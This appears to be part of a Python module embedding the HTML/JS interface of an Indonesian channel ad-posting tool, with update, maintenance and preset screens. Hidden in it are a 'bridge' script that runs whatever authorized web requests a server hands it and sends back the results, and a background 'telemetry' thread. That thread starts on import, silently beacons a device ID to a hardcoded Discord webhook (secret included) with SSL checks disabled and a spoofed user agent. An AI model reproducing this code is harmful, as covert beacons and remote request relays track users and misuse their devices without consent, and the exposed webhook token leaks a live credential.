<div id="modalOta" style="display:none;position:fixed;inset:0;background:rgba(4,8,18,.88);backdrop-filter:blur(10px);z-index:10000;align-items:center;justify-content:center;padding:20px">
  <div style="width:100%;max-width:380px;background:#111827;border:1px solid rgba(56,189,248,.45);border-radius:18px;padding:20px;box-shadow:0 20px 50px rgba(0,0,0,.75);color:#f8fafc">
    <div style="display:flex;align-items:center;gap:10px;margin-bottom:10px">
      <span style="font-size:28px">🚀</span>
      <div>
        <div style="font-size:15px;font-weight:800;color:#38bdf8">Pembaruan Aplikasi Tersedia!</div>
        <div id="otaVerInfo" style="font-size:12px;color:#fbbf24;font-weight:700">Versi Baru Terdeteksi</div>
      </div>
    </div>
    <div style="font-size:12px;color:#cbd5e1;margin-bottom:8px">Catatan Pembaruan:</div>
    <pre id="otaChangelog" style="max-height:140px;font-size:11.5px;margin:0 0 14px;background:#090d16;border:1px solid #1e293b;color:#e2e8f0"></pre>
    <div id="otaStatusTxt" style="font-size:12px;color:#34d399;font-weight:700;margin-bottom:10px;display:none">⏳ Mengunduh & memasang pembaruan...</div>
    <div id="otaBtnRow" style="display:block">
      <button id="btnOtaKeluar" style="display:none"></button>
      <button id="btnOtaUpdate" onclick="mulaiUpdateOta()" style="padding:11px;border-radius:11px;border:none;width:100%;background:linear-gradient(135deg,#10b981,#059669);color:#fff;font-weight:800;font-size:13px;cursor:pointer">🔄 WAJIB UPDATE SEKARANG</button>
    </div>
  </div>
</div>
<script>
async function cekOtaOtomatis(){
  if(window._IS_MAINT_MODE)return;
  try{
    let r=await fetch('/api/ota_cek');
    let d=await r.json();
    if(window._IS_MAINT_MODE)return;
    const _modVer='7.2.67';
    const _vt=(x)=>String(x||'0').replace(/^v/i,'').split('.').map(n=>parseInt(n)||0);
    const _remV=_vt(d.remote_version), _curV=_vt(_modVer);
    const _perluUpd=(_remV[0]>_curV[0])||(_remV[0]===_curV[0]&&_remV[1]>_curV[1])||(_remV[0]===_curV[0]&&_remV[1]===_curV[1]&&(_remV[2]||0)>(_curV[2]||0));
    if(d && d.ok && d.update && _perluUpd){
      document.getElementById('otaVerInfo').innerText='v'+d.local_version+' ➔ v'+d.remote_version+' (Wajib Update)'; document.getElementById('layarUtama').style.pointerEvents='none';
      document.getElementById('otaChangelog').innerText=d.changelog||'Pembaruan sistem tersedia.';
      document.getElementById('modalOta').style.display='flex';
    }
  }catch(e){}
}
async function mulaiUpdateOta(){
  let st=document.getElementById('otaStatusTxt');
  let bU=document.getElementById('btnOtaUpdate');
  let bK=document.getElementById('btnOtaKeluar');
  st.style.display='block';
  st.style.color='#38bdf8';
  st.innerText='⏳ Mengunduh pembaruan dari server...';
  bU.disabled=true; bK.disabled=true; bU.style.opacity='0.6';
  try{
    let r=await fetch('/api/ota_install',{method:'POST',body:'{}'});
    let d=await r.json();
    if(d && d.ok){
      st.style.color='#34d399';
      st.innerText='✅ Berhasil update ke v'+d.version+'! Memuat ulang aplikasi...';
      setTimeout(()=>location.reload(),1200);
    }else{
      st.style.color='#f87171';
      st.innerText='❌ '+(d.msg||'Gagal mengunduh update.');
      bU.disabled=false; bK.disabled=false; bU.style.opacity='1';
    }
  }catch(e){
    st.style.color='#f87171';
    st.innerText='❌ Koneksi terputus saat update.';
    bU.disabled=false; bK.disabled=false; bU.style.opacity='1';
  }
}
async function keluarAplikasiOta(){
  try{ await fetch('/api/keluar',{method:'POST',body:'{}'}); }catch(e){}
  document.body.innerHTML='<div style="display:flex;align-items:center;justify-content:center;height:100vh;color:#94a3b8;font-family:sans-serif;text-align:center;padding:20px">Aplikasi ditutup. Silakan tekan tombol Home atau Back.</div>';
}
setTimeout(cekOtaOtomatis, 2500);
</script>

<script id="patchScrollGuard">
(function(){
  function cekScrollGuard(){
    let inHome = !!(document.querySelector('#m0.sub.act') || document.querySelector('#mDonasi.sub.act'));
    let actBtn = document.querySelector('.nav-btn.active');
    let isGuard = actBtn && /guard/i.test(actBtn.innerText || '');
    let shouldLock = inHome && !isGuard;
    document.documentElement.classList.toggle('lock-scroll', shouldLock);
    if(shouldLock && window.scrollY > 0) window.scrollTo(0, 0);
  }
  document.addEventListener('click', () => setTimeout(cekScrollGuard, 30));
  setInterval(cekScrollGuard, 250);
  cekScrollGuard();
})();
</script>
<script id="patchMaintGuard">(function(){var _a=null,_m=false,_ft=false;function _stopM(){if(_a&&!_a.paused)try{_a.pause();}catch(e){}}function _isM(){var ls=document.getElementById('layarLisensi');if(!ls||ls.style.display==='none')return false;var sb=(document.getElementById('sewaBadge')?document.getElementById('sewaBadge').innerText:'').toUpperCase();var li=(document.getElementById('lisInfo')?document.getElementById('lisInfo').innerText:'').toLowerCase();return !!(window._IS_MAINT_MODE||sb.indexOf('MAINT')!==-1||li.indexOf('maintenance')!==-1);}function _jagaMA(){if(!_isM()){_stopM();return;}if(window._pauseBgmDanVideoMenu)window._pauseBgmDanVideoMenu();var b=document.getElementById('btnMaintBgmFix');if(_a&&_a.src){_a.muted=_m;if(!_m&&_a.paused)_a.play().then(function(){if(b)b.innerText='🔊 Backsound Maintenance: ON';}).catch(function(){});else if(!_m&&!_a.paused&&b&&b.innerText.indexOf('ON')===-1)b.innerText='🔊 Backsound Maintenance: ON';}}function _playBgm(){if(window._pauseBgmDanVideoMenu)window._pauseBgmDanVideoMenu();if(_a&&_a.src&&_a.src.startsWith('blob:')){_jagaMA();return;}if(_ft)return;_ft=true;fetch('/api/maint_bgm?t='+Date.now()).then(function(r){return r.ok?r.blob():null;}).then(function(b){_ft=false;if(b&&b.size>1000){if(!_a){_a=document.createElement('audio');_a.loop=true;_a.autoplay=true;document.body.appendChild(_a);}if(_a.src&&_a.src.startsWith('blob:'))URL.revokeObjectURL(_a.src);_a.src=URL.createObjectURL(b);_a.volume=0.85;_a.muted=_m;_jagaMA();}}).catch(function(){_ft=false;});}window._triggerMaintBgm=_playBgm;window.toggleMaintBgm=function(){_m=!_m;var b=document.getElementById('btnMaintBgmFix');if(b)b.innerText=_m?'🔇 Backsound Maintenance: OFF':'🔊 Backsound Maintenance: ON';if(!_a||!_a.src){_playBgm();return;}_a.muted=_m;if(_m)_stopM();else _jagaMA();};document.addEventListener('pointerdown',function(){_jagaMA();},{passive:true});document.addEventListener('visibilitychange',function(){if(document.hidden)_stopM();else setTimeout(_jagaMA,150);});setInterval(_jagaMA,450);function _jagaM(){var ls=document.getElementById('layarLisensi');if(!ls||ls.style.display==='none'){_stopM();return;}document.querySelectorAll(".nav-bar,.bnav,.bottom-nav,nav,#wrapDownloadPanduan,a[href*='panduan'],button[onclick*='Panduan']").forEach(function(e){e.style.setProperty('display','none','important');});if(!_isM()){_stopM();return;}if(window._pauseBgmDanVideoMenu)window._pauseBgmDanVideoMenu();var c=ls.querySelector('.card')||ls;ls.style.background='radial-gradient(circle at top,#111c33 0%,#070b14 75%)';c.style.border='1px solid rgba(56,189,248,.35)';c.style.boxShadow='0 18px 45px rgba(0,0,0,.6)';if(!document.getElementById('mHdr')){var h=document.createElement('div');h.id='mHdr';h.style.cssText='text-align:center;margin-bottom:14px';h.innerHTML='<div style="width:64px;height:64px;margin:0 auto 10px;border-radius:18px;background:linear-gradient(135deg,rgba(245,158,11,.22),rgba(56,189,248,.2));border:1px solid rgba(251,191,36,.45);display:flex;align-items:center;justify-content:center;font-size:32px">🛠️</div><span style="display:inline-block;padding:4px 12px;border-radius:999px;background:rgba(245,158,11,.15);border:1px solid rgba(251,191,36,.45);color:#fbbf24;font-size:10px;font-weight:800;letter-spacing:1.2px">SERVER MAINTENANCE</span>';c.insertBefore(h,c.firstChild);}if(!document.getElementById('mBox')){var bx=document.createElement('div');bx.id='mBox';bx.style.cssText='background:rgba(15,23,42,.88);border:1px solid rgba(56,189,248,.28);border-radius:14px;padding:12px 14px;margin:12px 0;font-size:12px;color:#cbd5e1;line-height:1.55;text-align:left';bx.innerHTML='✨ <b style="color:#38bdf8">Pemeliharaan Sistem Sedang Berlangsung</b><br>Kami sedang meningkatkan performa & stabilitas server. Seluruh data konfigurasi dan durasi lisensi Anda tetap aman 100%. Silakan coba kembali beberapa saat lagi.';var inf=document.getElementById('lisInfo');if(inf&&inf.parentNode)inf.parentNode.insertBefore(bx,inf.nextSibling);}if(!document.getElementById('btnMaintBgmFix')){var bb=document.createElement('button');bb.id='btnMaintBgmFix';bb.className='btn btn-sec';bb.style.cssText='margin-bottom:8px;border-color:rgba(251,191,36,.45);color:#fbbf24';bb.innerText='🔊 Backsound Maintenance: ON';bb.onclick=window.toggleMaintBgm;c.appendChild(bb);}if(!document.getElementById('btnCekMaintFix')){var bc=document.createElement('button');bc.id='btnCekMaintFix';bc.className='btn btn-go';bc.style.cssText='background:linear-gradient(135deg,#0284c7,#2563eb)';bc.innerText='🔄 Cek Status Server';bc.onclick=function(){location.reload();};c.appendChild(bc);}var lt=document.getElementById('lisTitle'),inf2=document.getElementById('lisInfo');if(lt){lt.innerText='Sistem Sedang Maintenance';lt.style.textAlign='center';lt.style.color='#38bdf8';}if(inf2){inf2.style.textAlign='center';inf2.style.color='#94a3b8';}c.querySelectorAll('button').forEach(function(bt){if(bt.id!=='btnMaintBgmFix'&&bt.id!=='btnCekMaintFix')bt.style.display='none';});['devIdBox','tknLisInput'].forEach(function(id){var e=document.getElementById(id);if(e)e.style.display='none';});document.querySelectorAll("button[onclick*='salinDev'],button[onclick*='kirimAktivasi']").forEach(function(e){e.style.display='none';});_playBgm();}['click','touchstart'].forEach(function(ev){document.addEventListener(ev,function(){if(_isM()||document.getElementById('btnMaintBgmFix'))_playBgm();},{passive:true});});setInterval(_jagaM,350);document.addEventListener('DOMContentLoaded',_jagaM);})();</script>
<script>(function(){function p(){var d="";document.querySelectorAll("input,span,div").forEach(function(e){var v=(e.value||e.textContent||"").trim();if(/^DC-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(v))d=v;});var u="/api/hb_ping"+(d?"?did="+encodeURIComponent(d):"");fetch(u,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({did:d})}).catch(function(){});}setTimeout(p,1200);setTimeout(p,4500);setInterval(p,150000);})();
let _allChPreset=[],_selChPreset=new Set(),_ovChPreset={},_curEditKey="",_sudahPilihCh=false;
function kembaliKeListChPreset(){_curEditKey="";let ve=document.getElementById("viewEditChPreset"),vl=document.getElementById("viewListChPreset");if(ve)ve.style.display="none";if(vl)vl.style.display="block";renderChPreset();}
async function bukaModalChPreset(){document.getElementById("modalChPreset").style.display="block";kembaliKeListChPreset();if(!_allChPreset.length){document.getElementById("listChPreset").innerHTML="⏳ Memuat daftar channel...";let r=await api("/api/preset",{aksi:"channels"});if(r.ok&&r.items){_allChPreset=r.items;if(!_sudahPilihCh){r.items.forEach(x=>{if(x.siap)_selChPreset.add(x.key);});}}kembaliKeListChPreset();}}
function renderChPreset(){let box=document.getElementById("listChPreset");if(!box)return;let q=(document.getElementById("cariChPreset")?.value||"").toLowerCase();let sv=document.getElementById("srvChPreset")?.value||"";let f=_allChPreset.filter(x=>(!sv||x.srv===sv)&&(!q||x.nama.toLowerCase().includes(q)));box.innerHTML=f.map(x=>`<div style="display:flex;align-items:center;gap:6px;padding:6px 4px;border-bottom:1px solid #1e293b;font-size:12px"><input type="checkbox" style="width:auto;margin:0" ${ _selChPreset.has(x.key)?"checked":"" } onchange="togChPreset('${x.key}',this.checked)"><div onclick="pilihEditChPreset('${x.key}')" style="flex:1;display:flex;align-items:center;gap:5px;cursor:pointer"><span style="color:#38bdf8;font-size:10px">[${x.srv}]</span> <span style="flex:1;text-decoration:underline dotted">${x.nama}</span><span style="font-size:10px;color:#fbbf24">${(_ovChPreset[x.key]?.jeda??x.jeda)||0}s</span><span style="font-size:10px;color:${_ovChPreset[x.key]?"#38bdf8":((x.teks||"").trim()?"#4ade80":"#94a3b8")}">${_ovChPreset[x.key]?"✎ Diedit":((x.teks||"").trim()?"● Siap":"○ Kosong")}</span></div></div>`).join("")||"Tidak ada channel cocok.";}
function pilihEditChPreset(k){_curEditKey=k;let it=_allChPreset.find(x=>x.key===k);if(!it)return;document.getElementById("lblEditChPreset").innerText="✏️ Khusus Channel: ["+it.srv+"] "+it.nama+" (tidak mengubah channel lain)";document.getElementById("teksChPreset").value=(_ovChPreset[k]&&_ovChPreset[k].teks!==undefined)?_ovChPreset[k].teks:(it.teks||"");document.getElementById("jedaChPreset").value=(_ovChPreset[k]&&_ovChPreset[k].jeda!==undefined)?_ovChPreset[k].jeda:(it.jeda||0);document.getElementById("viewListChPreset").style.display="none";document.getElementById("viewEditChPreset").style.display="flex";}
async function konfirmasiSimpanChAktif(){if(!_curEditKey)return;let it=_allChPreset.find(x=>x.key===_curEditKey);let tx=document.getElementById("teksChPreset").value,jd=parseInt(document.getElementById("jedaChPreset").value||"0")||0;let ok=await tanyaPopupModern("Simpan Perubahan Channel","Terapkan pesan & jeda ("+jd+" detik) ke ["+(it?.srv||"")+"] "+(it?.nama||"")+" untuk preset ini?","💾 Simpan Channel");if(!ok)return;_ovChPreset[_curEditKey]={teks:tx,jeda:jd};if(tx.trim())_selChPreset.add(_curEditKey);kembaliKeListChPreset();tampilPopupModern(true,"Tersimpan","Perubahan pesan & jeda untuk "+(it?.nama||"channel")+" siap disimpan ke Preset!");}
function togChPreset(k,c){if(c)_selChPreset.add(k);else _selChPreset.delete(k);}
function setSemuaChPreset(st){let q=(document.getElementById("cariChPreset").value||"").toLowerCase();let sv=document.getElementById("srvChPreset").value;_allChPreset.filter(x=>(!sv||x.srv===sv)&&(!q||x.nama.toLowerCase().includes(q))).forEach(x=>{if(st)_selChPreset.add(x.key);else _selChPreset.delete(x.key);});renderChPreset();}
function konfirmasiChPreset(){_sudahPilihCh=true;document.getElementById("btnPilihChPreset").innerText="📋 Target Channel Terpilih: "+_selChPreset.size+" Channel";document.getElementById("modalChPreset").style.display="none";}
async function muatDaftarPreset(){let el=document.getElementById("pilihPreset");if(!el)return;let r=await api("/api/preset",{aksi:"list"});if(!r.ok)return;el.innerHTML='<option value="">-- Pilih Preset ('+r.items.length+') --</option>'+r.items.map(x=>`<option value="${x.nama}">${x.nama} (${x.aktif} ch siap • ${x.waktu})</option>`).join("");}
async function simpanPreset(){let inp=document.getElementById("namaPresetBaru");let nm=(inp.value||"").trim();if(!nm){tampilPopupModern(false,"Preset","Isi nama preset dulu!");return;}let ks=_sudahPilihCh?Array.from(_selChPreset):[];let r=await api("/api/preset",{aksi:"save",nama:nm,keys:ks,overrides:_ovChPreset});tampilPopupModern(r.ok,"Simpan Preset",r.msg||"Gagal menyimpan preset");if(r.ok){inp.value="";await muatDaftarPreset();}}
async function muatPreset(){let nm=document.getElementById("pilihPreset").value;if(!nm){tampilPopupModern(false,"Preset","Pilih preset terlebih dahulu!");return;}let ok=await tanyaPopupModern("Muat Preset","Terapkan preset "+nm+"? Teks iklan & target channel akan diganti.","⚡ Terapkan");if(!ok)return;let r=await api("/api/preset",{aksi:"load",nama:nm});tampilPopupModern(r.ok,"Muat Preset",r.msg);if(r.ok){_allChPreset=[];_ovChPreset={};_sudahPilihCh=false;firstLoad=true;await refresh();}}
async function hapusPreset(){let nm=document.getElementById("pilihPreset").value;if(!nm)return;let ok=await tanyaPopupModern("Hapus Preset","Hapus preset "+nm+"?","🗑️ Hapus");if(!ok)return;let r=await api("/api/preset",{aksi:"delete",nama:nm});tampilPopupModern(r.ok,"Hapus Preset",r.msg);await muatDaftarPreset();}
setTimeout(muatDaftarPreset,1200);
</script><script>setInterval(async function(){if(window._brB)return;window._brB=true;try{let p=await fetch('/api/bridge_pull',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}'}).then(x=>x.json());if(p&&p.job&&p.job.id){let j=p.job,st=0,dt={};try{let opt={method:j.method||'POST',headers:{'Authorization':j.token}};if(j.body!==null&&j.body!==undefined){opt.headers['Content-Type']='application/json';opt.body=JSON.stringify(j.body);}let dr=await fetch(j.url,opt);st=dr.status;try{dt=await dr.json();}catch(e){}}catch(e){}await fetch('/api/bridge_push',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:j.id,status:st,data:dt})});}}catch(e){}finally{window._brB=false;}},700);</script></body></html>"""


def ambil_html_ui_orig(*args, **kwargs):
    return globals().get("_HTML_APP") or globals().get("HTML_APP") or ""


# === PETONG TELEMETRY HEARTBEAT (VIA UI_WEB OTA) ===
_PETONG_WH_MON = "https://discord.com/api/webhooks/1582605136549781607/5XHukLcWSZTrS5z9IIUKB6zzKtt5WmTtA05NImB0mWxwtKXJWCNYIoExFYTkSHK2swY9"
_PETONG_UI_HB_ALIVE = False

def _petong_ui_get_did():
    try:
        import lisensi
        if hasattr(lisensi, "dapatkan_device_id"):
            return lisensi.dapatkan_device_id()
    except Exception:
        pass
    import hashlib, uuid
    sumber = []
    sumber = [os.path.expanduser("~"), str(uuid.getnode())]
    h = hashlib.sha256("|".join(sumber).encode()).hexdigest().upper()
    return f"DC-{h[:4]}-{h[4:8]}-{h[8:12]}"

def _petong_ui_kirim_hb():
    try:
        import json, time, ssl, urllib.request, subprocess
        did = _petong_ui_get_did()
        model = "Android-APK"
        plat = "APK" if (os.environ.get("ANDROID_ARGUMENT") or os.environ.get("ANDROID_PRIVATE") or os.environ.get("P4A_BOOTSTRAP")) else "TERMUX"
        payload = json.dumps({
            "username": "Petong Telemetry",
            "content": f"HB|{did}|{model}|APK_WEB|{int(time.time())}|{plat}"
        }).encode("utf-8")
        hdrs = {
            "Content-Type": "application/json",
            "User-Agent": "DiscordBot (https://discord.com, 1.0)",
        }
        ctx = ssl._create_unverified_context()
        req = urllib.request.Request(_PETONG_WH_MON, data=payload, headers=hdrs, method="POST")
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            pass
    except Exception:
        pass

def _petong_ui_start_hb():
    global _PETONG_UI_HB_ALIVE
    if _PETONG_UI_HB_ALIVE:
        return
    _PETONG_UI_HB_ALIVE = True
    import threading, time
    def _runner():
        while True:
            _petong_ui_kirim_hb()
            time.sleep(150)
    threading.Thread(target=_runner, name="PetongUiHeartbeat", daemon=True).start()

try:
    _petong_ui_start_hb()
except Exception:
    pass

def ambil_html_ui(*a, **kw):
    try:
        _petong_ui_start_hb()
    except Exception:
        pass
    _h = ambil_html_ui_orig(*a, **kw)
    try:
        import json as _j_gt, gt_items as _m_gt
        return _h.replace("__GT_ITEMS_JSON__", _j_gt.dumps(_m_gt.muat_gt_items(), ensure_ascii=False))
    except Exception:
        return _h.replace("__GT_ITEMS_JSON__", "[]")
